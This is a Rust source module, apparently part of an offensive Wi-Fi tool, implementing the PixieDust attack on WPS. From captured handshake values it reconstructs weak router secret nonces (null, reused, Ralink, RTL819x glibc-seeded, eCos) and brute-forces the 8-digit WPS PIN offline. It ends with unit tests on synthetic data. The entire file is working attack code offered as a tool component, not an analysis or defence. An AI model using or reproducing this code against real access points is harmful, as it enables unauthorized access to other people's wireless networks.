//! Native PixieDust offline PIN recovery (`campaigns/wps/pixie.py`).
//!
//! Tries the weak-entropy cases of the WPS M3 secret nonces (null, nonce-reuse,
//! Ralink LFSR, RTL819x glibc timestamp, eCos LCGs) and brute-forces the PIN
//! halves offline. Pure/CPU-bound; callers that need isolation can run it in a
//! worker process.

use std::time::{SystemTime, UNIX_EPOCH};

use wifit3_crypto::prng::{
    ecos_knuth_recover, ecos_simple_recover, ecos_simplest_recover, find_glibc_nonce_seed,
    glibc_nonce, ralink_recover_pairs,
};
use wifit3_crypto::{PSK_LEN, SECRET_NONCE_LEN, e_or_r_hash, hmac_sha256, pin_is_valid};

use crate::wps::pins::{full_pin, join_halves};

/// Which weak-entropy case to try (or sweep) for the M3 secret nonces.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PixieMode {
    NullSecret,
    StaticSecret,
    Ralink,
    Rtl819x,
    /// Experimental; not in `DEFAULT_MODES` (the seed sweep is 2^25).
    EcosSimple,
    /// Experimental; not in `DEFAULT_MODES`.
    EcosSimplest,
    /// Experimental; not in `DEFAULT_MODES`.
    EcosKnuth,
}

impl PixieMode {
    /// The baseline's `PixieMode.name` (the Python enum member name), used in
    /// the campaign's "PixieDust found/half" log lines.
    pub const fn name(self) -> &'static str {
        match self {
            Self::NullSecret => "NULL_SECRET",
            Self::StaticSecret => "STATIC_SECRET",
            Self::Ralink => "RALINK",
            Self::Rtl819x => "RTL819X",
            Self::EcosSimple => "ECOS_SIMPLE",
            Self::EcosSimplest => "ECOS_SIMPLEST",
            Self::EcosKnuth => "ECOS_KNUTH",
        }
    }
}

/// The captured M3 facts needed for offline recovery.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PixieBundle {
    pub pke: Vec<u8>,
    pub pkr: Vec<u8>,
    pub e_hash1: Vec<u8>,
    pub e_hash2: Vec<u8>,
    pub e_nonce: Vec<u8>,
    pub authkey: Vec<u8>,
}

/// Outcome of a recovery attempt.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct PixieResult {
    pub pin: Option<String>,
    pub mode: Option<PixieMode>,
    pub found: bool,
    /// A proven first PIN half, set when PixieDust pinned P1 but not P2 (the
    /// RTL819x E-S2 seed was out of range): the caller locks it and finishes the
    /// second half online.
    pub first_half: Option<String>,
}

/// Tunables that replace the baseline's keyword arguments.
#[derive(Debug, Clone)]
pub struct PixieConfig {
    pub modes: Vec<PixieMode>,
    pub static_secrets: Vec<([u8; SECRET_NONCE_LEN], [u8; SECRET_NONCE_LEN])>,
    pub rtl_window: Option<(i64, i64)>,
    pub ecos_max_counter: u64,
    pub ecos_simplest_max_counter: u64,
    pub ecos_knuth_max_counter: u64,
}

/// RTL819x: E-S1's seed lies within this many seconds of the nonce seed,
/// E-S2's a few seconds after.
const RTL_ES1_SPAN: i64 = 600;
const RTL_ES2_SPAN: i64 = 10;
/// Default nonce-seed search: +/- a day around now (the enrollee seeds glibc
/// `random()` from `time()`).
const RTL_WINDOW_SEC: i64 = 86_400;
/// eCos simple: the top 7 seed bits come from the nonce, leaving a 25-bit sweep.
const ECOS_MAX_COUNTER: u64 = 0x0200_0000;

/// All modes, in the order a live capture should try them: the two instant table
/// lookups, the deterministic Ralink reconstruction, then the (bounded) RTL819x
/// timestamp search.
pub const DEFAULT_MODES: &[PixieMode] =
    &[PixieMode::NullSecret, PixieMode::StaticSecret, PixieMode::Ralink, PixieMode::Rtl819x];

impl Default for PixieConfig {
    fn default() -> Self {
        Self {
            modes: DEFAULT_MODES.to_vec(),
            static_secrets: Vec::new(),
            rtl_window: None,
            ecos_max_counter: ECOS_MAX_COUNTER,
            ecos_simplest_max_counter: 0,
            ecos_knuth_max_counter: 0,
        }
    }
}

const NULL_SECRET: [u8; SECRET_NONCE_LEN] = [0u8; SECRET_NONCE_LEN];

/// One mode's outcome: a full `pin`, a proven `first_half` only, or neither.
#[derive(Debug, Default)]
struct Found {
    pin: Option<String>,
    first_half: Option<String>,
}

/// Per-recovery PIN-half PSK cache: a half's PSK depends only on the AuthKey,
/// so it is built once and reused across every candidate secret nonce.
struct HalfOracle<'a> {
    bundle: &'a PixieBundle,
    empty_psk: [u8; PSK_LEN],
    cache: Vec<[u8; PSK_LEN]>,
}

impl<'a> HalfOracle<'a> {
    fn new(bundle: &'a PixieBundle) -> Self {
        let digest = hmac_sha256(&bundle.authkey, &[b""]);
        let mut empty_psk = [0u8; PSK_LEN];
        empty_psk.copy_from_slice(&digest[..PSK_LEN]);
        Self { bundle, empty_psk, cache: Vec::new() }
    }

    /// `first16(HMAC_AuthKey("%04d"))` for a 4-digit half, built lazily and
    /// shared by P1 and P2.
    fn psk(&mut self, value: u32) -> [u8; PSK_LEN] {
        while self.cache.len() <= value as usize {
            let half = format!("{:04}", self.cache.len());
            let digest = hmac_sha256(&self.bundle.authkey, &[half.as_bytes()]);
            let mut psk = [0u8; PSK_LEN];
            psk.copy_from_slice(&digest[..PSK_LEN]);
            self.cache.push(psk);
        }
        self.cache[value as usize]
    }

    /// Does `psk` under `secret_nonce` reproduce the captured E-Hash?
    fn matches(&self, secret_nonce: &[u8], psk: &[u8], expected_hash: &[u8]) -> bool {
        let got = e_or_r_hash(
            &self.bundle.authkey,
            secret_nonce,
            psk,
            &self.bundle.pke,
            &self.bundle.pkr,
        );
        got.as_slice() == expected_hash
    }
}

/// Try each PixieDust `mode` against a captured M3 `bundle`; the first full PIN
/// wins. If no mode yields a full PIN but one proved a first half, that half is
/// returned for the caller to finish online.
pub fn recover_pin(bundle: &PixieBundle) -> PixieResult {
    recover_pin_with(bundle, &PixieConfig::default())
}

/// `recover_pin` with explicit modes and sweep bounds (the baseline's keyword
/// arguments).
pub fn recover_pin_with(bundle: &PixieBundle, config: &PixieConfig) -> PixieResult {
    let mut oracle = HalfOracle::new(bundle);
    let mut partial: Option<(String, PixieMode)> = None;
    for &mode in &config.modes {
        let found = recover_one(&mut oracle, mode, config);
        if let Some(pin) = found.pin {
            return PixieResult { pin: Some(pin), mode: Some(mode), found: true, first_half: None };
        }
        if let Some(first_half) = found.first_half {
            if partial.is_none() {
                partial = Some((first_half, mode));
            }
        }
    }
    if let Some((first_half, mode)) = partial {
        return PixieResult {
            pin: None,
            mode: Some(mode),
            found: false,
            first_half: Some(first_half),
        };
    }
    PixieResult::default()
}

fn recover_one(oracle: &mut HalfOracle<'_>, mode: PixieMode, config: &PixieConfig) -> Found {
    match mode {
        PixieMode::NullSecret => Found {
            pin: recover_with_secret_pair(oracle, &NULL_SECRET, &NULL_SECRET),
            first_half: None,
        },
        PixieMode::StaticSecret => {
            if config.static_secrets.is_empty() {
                if let Some((e_s1, e_s2)) = static_secret_pairs(oracle.bundle) {
                    return Found {
                        pin: recover_with_secret_pair(oracle, &e_s1, &e_s2),
                        first_half: None,
                    };
                }
                return Found::default();
            }
            for (e_s1, e_s2) in &config.static_secrets {
                if let Some(pin) = recover_with_secret_pair(oracle, e_s1, e_s2) {
                    return Found { pin: Some(pin), first_half: None };
                }
            }
            Found::default()
        }
        PixieMode::Ralink => Found { pin: recover_ralink(oracle), first_half: None },
        PixieMode::Rtl819x => recover_rtl819x(oracle, config.rtl_window),
        PixieMode::EcosSimple => {
            let e_nonce = oracle.bundle.e_nonce.clone();
            let pin = ecos_simple_recover(&e_nonce, config.ecos_max_counter)
                .and_then(|(e_s1, e_s2)| recover_with_secret_pair(oracle, &e_s1, &e_s2));
            Found { pin, first_half: None }
        }
        PixieMode::EcosSimplest => {
            if config.ecos_simplest_max_counter == 0 {
                return Found::default();
            }
            let e_nonce = oracle.bundle.e_nonce.clone();
            let pin = ecos_simplest_recover(&e_nonce, config.ecos_simplest_max_counter)
                .and_then(|(e_s1, e_s2)| recover_with_secret_pair(oracle, &e_s1, &e_s2));
            Found { pin, first_half: None }
        }
        PixieMode::EcosKnuth => {
            if config.ecos_knuth_max_counter == 0 {
                return Found::default();
            }
            let e_nonce = oracle.bundle.e_nonce.clone();
            let pin = ecos_knuth_recover(&e_nonce, config.ecos_knuth_max_counter)
                .and_then(|(e_s1, e_s2)| recover_with_secret_pair(oracle, &e_s1, &e_s2));
            Found { pin, first_half: None }
        }
    }
}

/// Known constant secret pair: some enrollees reuse the Enrollee nonce as both
/// secrets.
fn static_secret_pairs(
    bundle: &PixieBundle,
) -> Option<([u8; SECRET_NONCE_LEN], [u8; SECRET_NONCE_LEN])> {
    if bundle.e_nonce.len() != SECRET_NONCE_LEN {
        return None;
    }
    let mut nonce = [0u8; SECRET_NONCE_LEN];
    nonce.copy_from_slice(&bundle.e_nonce);
    Some((nonce, nonce))
}

/// Try Ralink secret pairs generated both before and after the captured enrollee
/// nonce.
fn recover_ralink(oracle: &mut HalfOracle<'_>) -> Option<String> {
    let e_nonce = oracle.bundle.e_nonce.clone();
    let (before, after) = ralink_recover_pairs(&e_nonce)?;
    for (e_s1, e_s2) in [before, after] {
        if let Some(pin) = recover_with_secret_pair(oracle, &e_s1, &e_s2) {
            return Some(pin);
        }
    }
    None
}

/// RTL819x: find the glibc timestamp seed behind the nonce, then the nearby
/// seeds for E-S1 and E-S2. A first half proved against E-Hash1 escapes as a
/// partial even if E-S2's seed is missed.
fn recover_rtl819x(oracle: &mut HalfOracle<'_>, rtl_window: Option<(i64, i64)>) -> Found {
    let nonce = oracle.bundle.e_nonce.clone();
    if nonce.len() != SECRET_NONCE_LEN {
        return Found::default();
    }
    // glibc random() is 31-bit, so each 4-byte word of a genuine RTL819x nonce
    // has its top bit clear.
    if nonce[0] & 0x80 != 0 || nonce[4] & 0x80 != 0 || nonce[8] & 0x80 != 0 || nonce[12] & 0x80 != 0
    {
        return Found::default();
    }
    let (start, end) = rtl_window.unwrap_or_else(default_rtl_window);
    let Some(nonce_seed) = find_glibc_nonce_seed(&nonce, start, end) else {
        return Found::default();
    };

    let mut first4: Option<String> = None;
    let mut s1_seed = nonce_seed;
    'outer: for dist in 0..=RTL_ES1_SPAN {
        let candidates: Vec<i64> =
            if dist == 0 { vec![nonce_seed] } else { vec![nonce_seed + dist, nonce_seed - dist] };
        for candidate in candidates {
            let nonce_candidate = glibc_nonce(candidate as u32);
            if let Some(found) = find_first_half(oracle, &nonce_candidate) {
                first4 = Some(found);
                s1_seed = candidate;
                break 'outer;
            }
        }
    }
    let Some(first4) = first4 else {
        return Found::default();
    };

    for offset in 0..RTL_ES2_SPAN {
        let nonce_candidate = glibc_nonce((s1_seed + offset) as u32);
        if let Some(pin) = find_second_half(oracle, &nonce_candidate, &first4) {
            return Found { pin: Some(pin), first_half: None };
        }
    }
    Found { pin: None, first_half: Some(first4) }
}

fn default_rtl_window() -> (i64, i64) {
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_secs() as i64)
        .unwrap_or(0);
    (now + RTL_WINDOW_SEC, now - RTL_WINDOW_SEC)
}

fn recover_with_secret_pair(
    oracle: &mut HalfOracle<'_>,
    e_s1: &[u8],
    e_s2: &[u8],
) -> Option<String> {
    let first4 = find_first_half(oracle, e_s1)?;
    find_second_half(oracle, e_s2, &first4)
}

/// The 4-digit P1 whose PSK1 reproduces E-Hash1, or `""` for a zero-length
/// device password.
fn find_first_half(oracle: &mut HalfOracle<'_>, e_s1: &[u8]) -> Option<String> {
    let empty_psk = oracle.empty_psk;
    if oracle.matches(e_s1, &empty_psk, &oracle.bundle.e_hash1) {
        return Some(String::new());
    }
    for value in 0..10_000u32 {
        let psk = oracle.psk(value);
        if oracle.matches(e_s1, &psk, &oracle.bundle.e_hash1) {
            return Some(format!("{value:04}"));
        }
    }
    None
}

/// Find the valid WPS tails first, then accept invalid-checksum tails for
/// broken firmware.
fn find_second_half(oracle: &mut HalfOracle<'_>, e_s2: &[u8], first4: &str) -> Option<String> {
    if oracle.matches(e_s2, &oracle.empty_psk, &oracle.bundle.e_hash2) {
        return Some(first4.to_string());
    }
    for middle in 0..1_000u32 {
        let tail: String = full_pin(first4, &format!("{middle:03}")).chars().skip(4).collect();
        let value: u32 = tail.parse().expect("four decimal digits");
        let psk = oracle.psk(value);
        if oracle.matches(e_s2, &psk, &oracle.bundle.e_hash2) {
            return Some(format!("{first4}{tail}"));
        }
    }
    for value in 0..10_000u32 {
        let tail = format!("{value:04}");
        if pin_is_valid(&format!("{first4}{tail}")) {
            continue;
        }
        let psk = oracle.psk(value);
        if oracle.matches(e_s2, &psk, &oracle.bundle.e_hash2) {
            return Some(join_halves(first4, &tail));
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use wifit3_crypto::prng::{
        ecos_knuth_model, ecos_simple_model, ecos_simplest_model, ralink_forward_stream,
    };
    use wifit3_crypto::{PUBKEY_LEN, derive_psk};

    const PIN: &str = "12345670";

    fn authkey() -> Vec<u8> {
        vec![0x11; wifit3_crypto::AUTHKEY_LEN]
    }

    fn pke() -> Vec<u8> {
        vec![0x22; PUBKEY_LEN]
    }

    fn pkr() -> Vec<u8> {
        vec![0x33; PUBKEY_LEN]
    }

    fn e_nonce() -> Vec<u8> {
        vec![0x44; SECRET_NONCE_LEN]
    }

    fn bundle(pin: &str, e_s1: &[u8], e_s2: &[u8]) -> PixieBundle {
        bundle_for(pin, e_s1, e_s2, &e_nonce())
    }

    fn bundle_for(pin: &str, e_s1: &[u8], e_s2: &[u8], nonce: &[u8]) -> PixieBundle {
        let (psk1, psk2) = derive_psk(&authkey(), pin).expect("ascii pin");
        PixieBundle {
            pke: pke(),
            pkr: pkr(),
            e_hash1: e_or_r_hash(&authkey(), e_s1, &psk1, &pke(), &pkr()).to_vec(),
            e_hash2: e_or_r_hash(&authkey(), e_s2, &psk2, &pke(), &pkr()).to_vec(),
            e_nonce: nonce.to_vec(),
            authkey: authkey(),
        }
    }

    fn config_for(modes: &[PixieMode]) -> PixieConfig {
        PixieConfig { modes: modes.to_vec(), ..PixieConfig::default() }
    }

    #[test]
    fn null_secret_mode_recovers_pin() {
        let bundle = bundle(PIN, &[0u8; 16], &[0u8; 16]);
        let result = recover_pin_with(&bundle, &config_for(&[PixieMode::NullSecret]));
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(PIN));
        assert_eq!(result.mode, Some(PixieMode::NullSecret));
    }

    #[test]
    fn static_secret_mode_recovers_pin_from_candidate_pair() {
        let e_s1 = [0x12u8; 16];
        let e_s2 = [0x34u8; 16];
        let bundle = bundle("01030365", &e_s1, &e_s2);
        let config = PixieConfig {
            modes: vec![PixieMode::StaticSecret],
            static_secrets: vec![([0x56u8; 16], e_s2), (e_s1, e_s2)],
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some("01030365"));
        assert_eq!(result.mode, Some(PixieMode::StaticSecret));
    }

    #[test]
    fn static_secret_generator_survives_earlier_modes() {
        let pin = "01030365";
        let e_s1 = [0x12u8; 16];
        let e_s2 = [0x34u8; 16];
        let bundle = bundle(pin, &e_s1, &e_s2);
        let config = PixieConfig {
            modes: vec![PixieMode::NullSecret, PixieMode::StaticSecret],
            static_secrets: vec![(e_s1, e_s2)],
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin));
        assert_eq!(result.mode, Some(PixieMode::StaticSecret));
    }

    #[test]
    fn recover_pin_returns_not_found_when_secret_does_not_match() {
        let bundle = bundle(PIN, &[0x12u8; 16], &[0x34u8; 16]);
        let result = recover_pin_with(&bundle, &config_for(&[PixieMode::NullSecret]));
        assert!(!result.found);
        assert!(result.pin.is_none());
        assert!(result.mode.is_none());
        assert!(result.first_half.is_none());
    }

    #[test]
    fn second_half_recovery_uses_checksum_digit() {
        let first4 = "1234";
        let pin = full_pin(first4, "567");
        let bundle = bundle(&pin, &[0u8; 16], &[0u8; 16]);
        let result = recover_pin_with(&bundle, &config_for(&[PixieMode::NullSecret]));
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(&result.pin.as_deref().expect("pin")[4..], "5670");
    }

    #[test]
    fn second_half_recovery_accepts_a_wrong_checksum_pin() {
        // "12345678"'s 8th digit should be 0, not 8; sweeping all 10000 second
        // halves recovers factory PINs that ship with a wrong checksum digit.
        let e_s = [0u8; 16];
        let psk1 = hmac_sha256(&authkey(), &[b"1234"]);
        let psk2 = hmac_sha256(&authkey(), &[b"5678"]);
        let bundle = PixieBundle {
            pke: pke(),
            pkr: pkr(),
            e_hash1: e_or_r_hash(&authkey(), &e_s, &psk1[..PSK_LEN], &pke(), &pkr()).to_vec(),
            e_hash2: e_or_r_hash(&authkey(), &e_s, &psk2[..PSK_LEN], &pke(), &pkr()).to_vec(),
            e_nonce: e_nonce(),
            authkey: authkey(),
        };
        let result = recover_pin_with(&bundle, &config_for(&[PixieMode::NullSecret]));
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some("12345678"));
        assert!(!pin_is_valid(result.pin.as_deref().expect("pin")));
    }

    #[test]
    fn ralink_mode_recovers_pin() {
        let pin = full_pin("1357", "246");
        let stream = ralink_forward_stream(0x1234_5678, 48);
        let bundle = bundle_for(&pin, &stream[0..16], &stream[16..32], &stream[32..48]);
        let result = recover_pin_with(&bundle, &config_for(&[PixieMode::Ralink]));
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::Ralink));
    }

    #[test]
    fn ralink_mode_recovers_forward_secrets() {
        let pin = full_pin("1357", "246");
        let stream = ralink_forward_stream(0x1234_5678, 64);
        let bundle = bundle_for(&pin, &stream[32..48], &stream[48..64], &stream[16..32]);
        let result = recover_pin_with(&bundle, &config_for(&[PixieMode::Ralink]));
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::Ralink));
    }

    #[test]
    fn ralink_mode_skips_non_ralink_nonce() {
        let pin = full_pin("1357", "246");
        let stream = ralink_forward_stream(0x1234_5678, 48);
        let bundle = bundle_for(&pin, &stream[0..16], &stream[16..32], &[0x01; 16]);
        assert!(!recover_pin_with(&bundle, &config_for(&[PixieMode::Ralink])).found);
    }

    #[test]
    fn rtl819x_mode_recovers_pin() {
        let pin = full_pin("9753", "864");
        let seed: i64 = 1_700_000_000;
        let nonce = glibc_nonce(seed as u32);
        let bundle = bundle_for(&pin, &nonce, &nonce, &nonce);
        let config = PixieConfig {
            modes: vec![PixieMode::Rtl819x],
            rtl_window: Some((seed + 3, seed - 3)),
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::Rtl819x));
    }

    #[test]
    fn rtl819x_mode_recovers_pin_from_neighbouring_seeds() {
        let pin = full_pin("0001", "000");
        let seed: i64 = 1_700_000_000;
        let bundle = bundle_for(
            &pin,
            &glibc_nonce((seed + 1) as u32),
            &glibc_nonce((seed + 2) as u32),
            &glibc_nonce(seed as u32),
        );
        let config = PixieConfig {
            modes: vec![PixieMode::Rtl819x],
            rtl_window: Some((seed + 2, seed - 2)),
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::Rtl819x));
    }

    #[test]
    fn rtl819x_mode_rejects_non_glibc_nonce() {
        let pin = full_pin("9753", "864");
        let mut nonce = vec![0u8; 16];
        nonce[0] = 0x80;
        let bundle = bundle_for(&pin, &[0u8; 16], &[0u8; 16], &nonce);
        let config = PixieConfig {
            modes: vec![PixieMode::Rtl819x],
            rtl_window: Some((10, 0)),
            ..PixieConfig::default()
        };
        assert!(!recover_pin_with(&bundle, &config).found);
    }

    #[test]
    fn rtl819x_mode_absent_when_seed_outside_window() {
        let pin = full_pin("9753", "864");
        let seed: i64 = 1_700_000_000;
        let nonce = glibc_nonce(seed as u32);
        let bundle = bundle_for(&pin, &nonce, &nonce, &nonce);
        let config = PixieConfig {
            modes: vec![PixieMode::Rtl819x],
            rtl_window: Some((seed + 1000, seed + 900)),
            ..PixieConfig::default()
        };
        assert!(!recover_pin_with(&bundle, &config).found);
    }

    #[test]
    fn static_secret_nonce_reuse_recovers_pin() {
        let pin = full_pin("2468", "135");
        let nonce = [0xa1u8; 16];
        let bundle = bundle_for(&pin, &nonce, &nonce, &nonce);
        let result = recover_pin_with(&bundle, &config_for(&[PixieMode::StaticSecret]));
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::StaticSecret));
    }

    #[test]
    fn default_modes_recover_ralink_bundle() {
        let pin = full_pin("1357", "246");
        let stream = ralink_forward_stream(0xABCD_EF01, 48);
        let bundle = bundle_for(&pin, &stream[0..16], &stream[16..32], &stream[32..48]);
        let result = recover_pin(&bundle);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::Ralink));
    }

    #[test]
    fn ecos_simple_mode_recovers_pin() {
        let pin = full_pin("8642", "097");
        let seed = (0x05u32 << 25) | 137;
        let (nonce, es1, es2) = ecos_simple_model(seed);
        let bundle = bundle_for(&pin, &es1, &es2, &nonce);
        let config = PixieConfig {
            modes: vec![PixieMode::EcosSimple],
            ecos_max_counter: 1000,
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::EcosSimple));
    }

    #[test]
    fn ecos_simplest_mode_recovers_pin_when_explicitly_bounded() {
        let pin = full_pin("8642", "097");
        let (nonce, es1, es2) = ecos_simplest_model(137);
        let bundle = bundle_for(&pin, &es1, &es2, &nonce);
        let config = PixieConfig {
            modes: vec![PixieMode::EcosSimplest],
            ecos_simplest_max_counter: 1_000,
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::EcosSimplest));
    }

    #[test]
    fn ecos_knuth_mode_recovers_pin_when_explicitly_bounded() {
        let pin = full_pin("8642", "097");
        let (nonce, es1, es2) = ecos_knuth_model(137);
        let bundle = bundle_for(&pin, &es1, &es2, &nonce);
        let config = PixieConfig {
            modes: vec![PixieMode::EcosKnuth],
            ecos_knuth_max_counter: 1_000,
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::EcosKnuth));
    }

    #[test]
    fn empty_device_password_recovered() {
        // A zero-length device password hashes the empty string into both PSK
        // halves; neither the 0000-9999 nor the 000-999 sweep would reach it.
        let null = [0u8; 16];
        let result =
            recover_pin_with(&bundle("", &null, &null), &config_for(&[PixieMode::NullSecret]));
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(""));
        assert_eq!(result.mode, Some(PixieMode::NullSecret));
    }

    #[test]
    fn rtl819x_mode_recovers_pin_past_2038() {
        // Seeds >= 2^31 (Unix time from Jan 2038) are negative in glibc's int32
        // state; recovery must still reconstruct the nonce there.
        let pin = full_pin("9753", "864");
        let seed: i64 = (1i64 << 31) + 100_000;
        let nonce = glibc_nonce(seed as u32);
        let bundle = bundle_for(&pin, &nonce, &nonce, &nonce);
        let config = PixieConfig {
            modes: vec![PixieMode::Rtl819x],
            rtl_window: Some((seed + 3, seed - 3)),
            ..PixieConfig::default()
        };
        let result = recover_pin_with(&bundle, &config);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::Rtl819x));
    }
}
